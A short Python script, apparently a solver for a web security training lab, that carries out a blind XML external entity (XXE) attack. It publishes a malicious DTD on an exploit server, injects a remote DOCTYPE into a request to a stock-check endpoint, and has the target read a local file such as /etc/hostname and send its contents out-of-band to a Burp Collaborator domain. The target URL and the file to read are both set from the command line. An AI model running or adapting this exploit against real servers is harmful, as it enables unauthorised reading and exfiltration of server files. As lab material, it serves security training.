#!/usr/bin/env python3
import argparse

from .. import exploit_server
from ..client import base_parser, origin
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="exploit server URL")
    ap.add_argument("oob", help="Burp Collaborator domain")
    ap.add_argument("--path", default="/product/stock")
    ap.add_argument("--file", default="file:///etc/hostname")
    ap.add_argument("--body", default=vectors.XML)
    args = ap.parse_args()
    dtd = vectors.DTD_OOB.format(uri=args.file, oob=exploit_server.collaborator(args.oob).rstrip("/"))
    dtd_url = exploit_server.publish(origin(args.exploit), dtd, path="/exploit.dtd", deliver=False)
    print(vectors.send(args.url, args.path, vectors.doctype(args.body, vectors.REMOTE.format(dtd=dtd_url)), session=args.session))


if __name__ == "__main__":
    main()
